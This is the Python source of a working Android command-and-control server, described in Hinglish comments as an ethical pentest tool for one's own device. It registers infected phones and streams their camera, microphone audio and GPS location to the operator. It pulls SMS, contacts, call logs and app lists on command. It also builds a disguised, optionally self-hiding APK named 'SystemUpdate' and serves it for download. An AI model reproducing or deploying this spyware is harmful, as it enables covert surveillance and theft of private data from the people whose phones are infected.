#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Android C2 Server  (ethical pentest tool - apne device ke liye)
- Web dashboard: connected devices, permissions, commands, results
- Payload generator: web se Android APK banao
- Agent API: Android agent polling/register/result endpoints
"""
import json
import os
import re
import shutil
import socket
import sqlite3
import threading
import time
import uuid
from datetime import datetime, timezone

from flask import Flask, jsonify, render_template, request, send_from_directory

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DB_PATH = os.path.join(BASE_DIR, "c2.db")
PAYLOAD_DIR = os.path.join(BASE_DIR, "payloads")
WORK_DIR = os.path.join(BASE_DIR, "build_work")
KEYSTORE_DIR = os.path.join(BASE_DIR, "keystore")
AUDIO_DIR = os.path.join(BASE_DIR, "audio")

for _d in (PAYLOAD_DIR, WORK_DIR, KEYSTORE_DIR, AUDIO_DIR):
    os.makedirs(_d, exist_ok=True)

DB_LOCK = threading.Lock()
JOBS = {}
JOBS_LOCK = threading.Lock()

# live camera frames: aid -> (jpeg_bytes, timestamp)
FRAMES = {}
FRAMES_LOCK = threading.Lock()
# live voice chunks on disk under AUDIO_DIR/<aid>/chunk_%06d.m4a
AUDIO_MAX_CHUNKS = 600
AUDIO_LOCK = threading.Lock()
# live location: aid -> dict
LOCATIONS = {}
LOCATIONS_LOCK = threading.Lock()

MAX_FRAME_BYTES = 3 * 1024 * 1024
MAX_CHUNK_BYTES = 2 * 1024 * 1024

DEFAULT_PORT = int(os.environ.get("C2_PORT", "5000"))
ONLINE_SLACK = 45  # seconds

app = Flask(__name__, template_folder="templates", static_folder="static")


# ---------------------------------------------------------------- helpers
def now_iso():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def db_conn():
    conn = sqlite3.connect(DB_PATH, check_same_thread=False)
    conn.row_factory = sqlite3.Row
    return conn


def init_db():
    with DB_LOCK, db_conn() as c:
        c.executescript("""
        CREATE TABLE IF NOT EXISTS agents(
          id TEXT PRIMARY KEY,
          model TEXT, manufacturer TEXT, android_version TEXT, sdk INTEGER,
          android_id TEXT, app_version TEXT, carrier TEXT, network_type TEXT,
          battery INTEGER, permissions TEXT, first_seen TEXT, last_seen TEXT,
          ip TEXT, interval INTEGER DEFAULT 10
        );
        CREATE TABLE IF NOT EXISTS tasks(
          id TEXT PRIMARY KEY, agent_id TEXT, type TEXT, params TEXT, status TEXT,
          result TEXT, created_at TEXT, sent_at TEXT, completed_at TEXT
        );
        """)
        c.execute("CREATE INDEX IF NOT EXISTS idx_tasks_agent ON tasks(agent_id)")


def get_agent(aid):
    with DB_LOCK, db_conn() as c:
        row = c.execute("SELECT * FROM agents WHERE id=?", (aid,)).fetchone()
    return dict(row) if row else None


def upsert_agent(data):
    with DB_LOCK, db_conn() as c:
        c.execute("""INSERT INTO agents(id, model, manufacturer, android_version, sdk,
                     android_id, app_version, carrier, network_type, battery,
                     permissions, first_seen, last_seen, ip, interval)
                     VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)
                     ON CONFLICT(id) DO UPDATE SET
                       model=excluded.model, manufacturer=excluded.manufacturer,
                       android_version=excluded.android_version, sdk=excluded.sdk,
                       android_id=excluded.android_id, app_version=excluded.app_version,
                       carrier=excluded.carrier, network_type=excluded.network_type,
                       battery=excluded.battery, permissions=excluded.permissions,
                       last_seen=excluded.last_seen, ip=excluded.ip, interval=excluded.interval""",
                 (data["id"], data.get("model", ""), data.get("manufacturer", ""),
                  data.get("android_version", ""), data.get("sdk"),
                  data.get("android_id", ""), data.get("app_version", ""),
                  data.get("carrier", ""), data.get("network_type", ""),
                  data.get("battery"), data.get("permissions", "[]"),
                  now_iso(), now_iso(), data.get("ip", ""),
                  data.get("interval", 10)))


def touch_agent(aid, battery=None, network_type=None, ip=None):
    sets, vals = ["last_seen=?"], [now_iso()]
    if battery is not None:
        sets.append("battery=?"); vals.append(int(battery))
    if network_type:
        sets.append("network_type=?"); vals.append(str(network_type))
    if ip:
        sets.append("ip=?"); vals.append(str(ip))
    vals.append(aid)
    with DB_LOCK, db_conn() as c:
        c.execute(f"UPDATE agents SET {', '.join(sets)} WHERE id=?", vals)


def create_task(aid, ttype, params=None):
    tid = uuid.uuid4().hex[:16]
    with DB_LOCK, db_conn() as c:
        c.execute("INSERT INTO tasks(id, agent_id, type, params, status, created_at) VALUES(?,?,?,?,?,?)",
                  (tid, aid, ttype, json.dumps(params or {}), "pending", now_iso()))
    return tid


def next_pending_task(aid):
    with DB_LOCK, db_conn() as c:
        row = c.execute("""SELECT * FROM tasks WHERE agent_id=? AND status='pending'
                           ORDER BY created_at LIMIT 1""", (aid,)).fetchone()
        if row:
            c.execute("UPDATE tasks SET status='sent', sent_at=? WHERE id=?", (now_iso(), row["id"]))
    if not row:
        return None
    return {"id": row["id"], "type": row["type"], "params": json.loads(row["params"] or "{}")}


def complete_task(tid, status, result, agent_id=None):
    """Mark task done; jab agent_id diya ho toh task us agent ka hi hona chahiye."""
    with DB_LOCK, db_conn() as c:
        if agent_id:
            row = c.execute("SELECT id FROM tasks WHERE id=? AND agent_id=?", (tid, agent_id)).fetchone()
            if not row:
                return False
        c.execute("UPDATE tasks SET status=?, result=?, completed_at=? WHERE id=?",
                  (status, json.dumps(result, ensure_ascii=False), now_iso(), tid))
    return True


def list_agents():
    with DB_LOCK, db_conn() as c:
        rows = c.execute("SELECT * FROM agents ORDER BY last_seen DESC").fetchall()
    return [dict(r) for r in rows]


def agent_online(agent, interval=None):
    try:
        last = datetime.strptime(agent.get("last_seen", ""), "%Y-%m-%dT%H:%M:%SZ").replace(tzinfo=timezone.utc)
    except Exception:
        return False
    thr = max(ONLINE_SLACK, (interval or agent.get("interval") or 10) * 3)
    return (datetime.now(timezone.utc) - last).total_seconds() < thr


def lan_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    except Exception:
        return "127.0.0.1"
    finally:
        s.close()


# ---------------------------------------------------------------- pages
@app.route("/")
def page_dashboard():
    return render_template("dashboard.html")


@app.route("/payload")
def page_payload():
    return render_template("payload.html", server_ip=lan_ip(), server_port=DEFAULT_PORT)


@app.route("/device/<aid>")
def page_device(aid):
    return render_template("device.html", aid=aid)


# ---------------------------------------------------------------- agent API
@app.route("/api/agent/register", methods=["POST"])
def api_register():
    d = request.get_json(silent=True) or {}
    aid = str(d.get("id", "")).strip()
    if not aid:
        return jsonify(ok=False, error="missing id"), 400
    perms = d.get("permissions")
    if isinstance(perms, list):
        d["permissions"] = json.dumps(perms)
    else:
        d["permissions"] = "[]"
    d["ip"] = request.headers.get("X-Forwarded-For", request.remote_addr or "")
    d.setdefault("interval", 10)
    upsert_agent(d)
    return jsonify(ok=True, poll_interval=int(d.get("interval", 10)), server_time=now_iso())


@app.route("/api/agent/<aid>/poll")
def api_poll(aid):
    battery = request.args.get("battery")
    network = request.args.get("network")
    touch_agent(aid, battery=int(battery) if str(battery).isdigit() else None,
                network_type=network or None, ip=request.remote_addr)
    agent = get_agent(aid)
    interval = (agent or {}).get("interval") or 10
    task = next_pending_task(aid) if agent else None
    return jsonify(ok=True, poll_interval=int(interval), task=task, need_register=agent is None)


@app.route("/api/agent/<aid>/result", methods=["POST"])
def api_result(aid):
    d = request.get_json(silent=True) or {}
    tid = str(d.get("task_id", ""))
    status = str(d.get("status", "ok"))
    data = d.get("data") or {}
    if tid:
        complete_task(tid, status, data, agent_id=aid)
    snap = d.get("snapshot") or {}
    touch_agent(aid, battery=snap.get("battery"), network_type=snap.get("network"))
    return jsonify(ok=True)


# ---------------------------------------------------------------- live streams
# agent -> server: camera JPEG frames, voice chunks, location pings
@app.route("/api/agent/<aid>/stream/frame", methods=["POST"])
def api_stream_frame(aid):
    if not get_agent(aid):
        return jsonify(ok=False, error="agent not found"), 404
    body = request.get_data(cache=False)
    if len(body) > MAX_FRAME_BYTES:
        return jsonify(ok=False, error="frame too large"), 413
    if not body:
        return jsonify(ok=False, error="empty frame"), 400
    with FRAMES_LOCK:
        FRAMES[aid] = (body, time.time())
    return jsonify(ok=True, received=len(body))


@app.route("/api/agent/<aid>/stream", methods=["DELETE"])
def api_stream_clear(aid):
    with FRAMES_LOCK:
        FRAMES.pop(aid, None)
    return jsonify(ok=True)


@app.route("/api/stream/<aid>/frame.jpg")
def api_stream_frame_get(aid):
    with FRAMES_LOCK:
        item = FRAMES.get(aid)
    if not item:
        return jsonify(ok=False, error="no frame yet"), 404
    body, ts = item
    resp = app.response_class(body, mimetype="image/jpeg")
    resp.headers["Cache-Control"] = "no-store, no-cache, must-revalidate, max-age=0"
    resp.headers["Pragma"] = "no-cache"
    resp.headers["Expires"] = "0"
    resp.headers["X-Timestamp"] = str(ts)
    return resp


def audio_dir_for(aid):
    d = os.path.join(AUDIO_DIR, str(aid))
    os.makedirs(d, exist_ok=True)
    return d


@app.route("/api/agent/<aid>/audio/chunk", methods=["POST"])
def api_audio_chunk(aid):
    seq = request.args.get("seq", "0")
    seq = int(seq) if str(seq).isdigit() else 0
    body = request.get_data(cache=False)
    if len(body) > MAX_CHUNK_BYTES:
        return jsonify(ok=False, error="chunk too large"), 413
    if not body:
        return jsonify(ok=False, error="empty chunk"), 400
    d = audio_dir_for(aid)
    with AUDIO_LOCK:
        files = sorted(f for f in os.listdir(d) if f.startswith("chunk_") and f.endswith(".m4a"))
        while len(files) >= AUDIO_MAX_CHUNKS and files:
            os.remove(os.path.join(d, files[0]))
            files = files[1:]
        with open(os.path.join(d, "chunk_%06d.m4a" % seq), "wb") as f:
            f.write(body)
    return jsonify(ok=True, seq=seq, size=len(body))


@app.route("/api/stream/<aid>/audio/list")
def api_audio_list(aid):
    d = os.path.join(AUDIO_DIR, str(aid))
    if not os.path.isdir(d):
        return jsonify(ok=True, chunks=[], next_seq=0)
    files = sorted(f for f in os.listdir(d) if f.startswith("chunk_") and f.endswith(".m4a"))
    seqs = [int(f[6:12]) for f in files]
    return jsonify(ok=True, chunks=seqs, next_seq=(seqs[-1] + 1) if seqs else 0)


@app.route("/api/stream/<aid>/audio/chunk/<int:seq>")
def api_audio_chunk_get(aid, seq):
    return send_from_directory(os.path.join(AUDIO_DIR, str(aid)), "chunk_%06d.m4a" % seq,
                               mimetype="audio/mp4")


@app.route("/api/stream/<aid>/audio", methods=["DELETE"])
def api_audio_delete(aid):
    d = os.path.join(AUDIO_DIR, str(aid))
    if os.path.isdir(d):
        shutil.rmtree(d, ignore_errors=True)
    return jsonify(ok=True)


@app.route("/api/agent/<aid>/location", methods=["POST"])
def api_location_post(aid):
    d = request.get_json(silent=True) or {}
    lat, lon = d.get("lat"), d.get("lon")
    if lat is None or lon is None:
        return jsonify(ok=False, error="lat/lon missing"), 400
    with LOCATIONS_LOCK:
        LOCATIONS[aid] = {"lat": lat, "lon": lon, "accuracy": d.get("accuracy"),
                          "altitude": d.get("altitude"), "time": now_iso()}
    return jsonify(ok=True)


@app.route("/api/device/<aid>/location")
def api_location_get(aid):
    with LOCATIONS_LOCK:
        loc = LOCATIONS.get(aid)
    return jsonify(ok=True, location=dict(loc) if loc else None)


# ---------------------------------------------------------------- operator API
@app.route("/api/devices")
def api_devices():
    out = []
    for a in list_agents():
        online = agent_online(a)
        perms = json.loads(a.get("permissions") or "[]")
        out.append({
            "id": a["id"], "model": a.get("model", ""), "manufacturer": a.get("manufacturer", ""),
            "android_version": a.get("android_version", ""), "sdk": a.get("sdk"),
            "battery": a.get("battery"), "network_type": a.get("network_type", ""),
            "carrier": a.get("carrier", ""), "last_seen": a.get("last_seen", ""),
            "first_seen": a.get("first_seen", ""), "ip": a.get("ip", ""),
            "app_version": a.get("app_version", ""), "online": online,
            "permissions_count": len(perms), "permissions": perms,
        })
    return jsonify(ok=True, devices=out, count=len(out))


@app.route("/api/device/<aid>")
def api_device(aid):
    a = get_agent(aid)
    if not a:
        return jsonify(ok=False, error="agent not found"), 404
    a["online"] = agent_online(a)
    a["permissions"] = json.loads(a.get("permissions") or "[]")
    return jsonify(ok=True, agent=a)


@app.route("/api/device/<aid>/tasks")
def api_device_tasks(aid):
    with DB_LOCK, db_conn() as c:
        rows = c.execute("SELECT * FROM tasks WHERE agent_id=? ORDER BY created_at DESC LIMIT 100",
                         (aid,)).fetchall()
    out = []
    for r in rows:
        out.append({
            "id": r["id"], "type": r["type"], "params": json.loads(r["params"] or "{}"),
            "status": r["status"], "result": json.loads(r["result"] or "{}"),
            "created_at": r["created_at"], "completed_at": r["completed_at"],
        })
    return jsonify(ok=True, tasks=out)


@app.route("/api/device/<aid>/command", methods=["POST"])
def api_command(aid):
    d = request.get_json(silent=True) or {}
    ttype = str(d.get("type", "")).strip()
    if not ttype:
        return jsonify(ok=False, error="missing type"), 400
    if not get_agent(aid):
        return jsonify(ok=False, error="agent not found"), 404
    params = d.get("params") or {}
    if ttype == "grab_all":
        created = []
        for sub in ("sms_dump", "contacts", "call_log", "location", "apps", "battery", "device_info", "network_info"):
            created.append(create_task(aid, sub, params))
        return jsonify(ok=True, task_ids=created, count=len(created))
    tid = create_task(aid, ttype, params)
    return jsonify(ok=True, task_id=tid)


@app.route("/api/me")
def api_me():
    return jsonify(ok=True, lan_ip=lan_ip(), port=DEFAULT_PORT,
                   download_base=f"http://{lan_ip()}:{DEFAULT_PORT}")


# ---------------------------------------------------------------- payload generator
VALID_PKG = re.compile(r"^[a-z][a-z0-9_]*(\.[a-z][a-z0-9_]*)+$")
VALID_IP = re.compile(r"^[0-9]{1,3}(\.[0-9]{1,3}){3}$")


@app.route("/api/payload/generate", methods=["POST"])
def api_generate_payload():
    d = request.get_json(silent=True) or {}
    server_ip = str(d.get("server_ip", "")).strip()
    port = int(d.get("port", 0) or 0)
    app_name = str(d.get("app_name", "")).strip() or "SystemUpdate"
    package = str(d.get("package", "")).strip() or "com.hacker.c2"
    interval = int(d.get("poll_interval", 10) or 10)
    auto_hide = str(d.get("auto_hide", "")).strip().lower() in ("1", "true", "yes", "on")

    if not VALID_IP.match(server_ip):
        return jsonify(ok=False, error="Server IP valid nahi hai (e.g. 192.168.1.5)")
    if not (1 <= port <= 65535):
        return jsonify(ok=False, error="Port valid nahi hai")
    if not VALID_PKG.match(package):
        return jsonify(ok=False, error="Package name invalid (e.g. com.test.agent)")
    interval = max(2, min(interval, 120))

    job_id = uuid.uuid4().hex[:12]
    job = {"status": "running", "log": [], "filename": None, "error": None, "size": 0, "done": False}
    with JOBS_LOCK:
        JOBS[job_id] = job

    def log(msg):
        job["log"].append(f"[{datetime.now().strftime('%H:%M:%S')}] {msg}")

    def worker():
        try:
            import build_apk
            path = build_apk.build(server_ip=server_ip, port=port, app_name=app_name,
                                   package=package, poll_interval=interval,
                                   auto_hide=auto_hide,
                                   work_root=WORK_DIR, payload_dir=PAYLOAD_DIR,
                                   keystore_dir=KEYSTORE_DIR, progress=log)
            job["filename"] = os.path.basename(path)
            job["size"] = os.path.getsize(path)
            job["status"] = "done"
            log(f"APK ready: {job['filename']} ({job['size']} bytes)")
        except Exception as exc:  # noqa: BLE001
            job["status"] = "error"
            job["error"] = str(exc)
            log(f"ERROR: {exc}")
        finally:
            job["done"] = True

    threading.Thread(target=worker, daemon=True).start()
    return jsonify(ok=True, job_id=job_id)


@app.route("/api/payload/status/<job_id>")
def api_payload_status(job_id):
    with JOBS_LOCK:
        job = dict(JOBS.get(job_id) or {})
    if not job:
        return jsonify(ok=False, error="job not found"), 404
    return jsonify(ok=True, **job, download_url=f"/download/{job['filename']}" if job.get("filename") else None)


@app.route("/download/<path:filename>")
def download(filename):
    return send_from_directory(PAYLOAD_DIR, filename, as_attachment=True)


@app.route("/api/qr/svg")
def api_qr_svg():
    url = request.args.get("url", "")
    if not url.startswith(("http://", "https://")):
        return jsonify(ok=False, error="bad url"), 400
    try:
        import base64
        import io
        import pyqrcode
    except Exception:
        return jsonify(ok=False, error="pyqrcode not installed"), 501
    qr = pyqrcode.create(url, error="L")
    buf = io.BytesIO()
    qr.svg(buf, scale=6)
    b64 = base64.b64encode(buf.getvalue()).decode("ascii")
    return "data:image/svg+xml;base64," + b64


# ---------------------------------------------------------------- main
if __name__ == "__main__":
    init_db()
    print("=" * 60)
    print("  Android C2 Server")
    print("=" * 60)
    ip = lan_ip()
    print(f"  Dashboard  : http://{ip}:{DEFAULT_PORT}/")
    print(f"  Payload    : http://{ip}:{DEFAULT_PORT}/payload")
    print(f"  (phone se bhi same WiFi par yehi URL kholna)")
    print("=" * 60)
    app.run(host="0.0.0.0", port=DEFAULT_PORT, threaded=True, use_reloader=False)
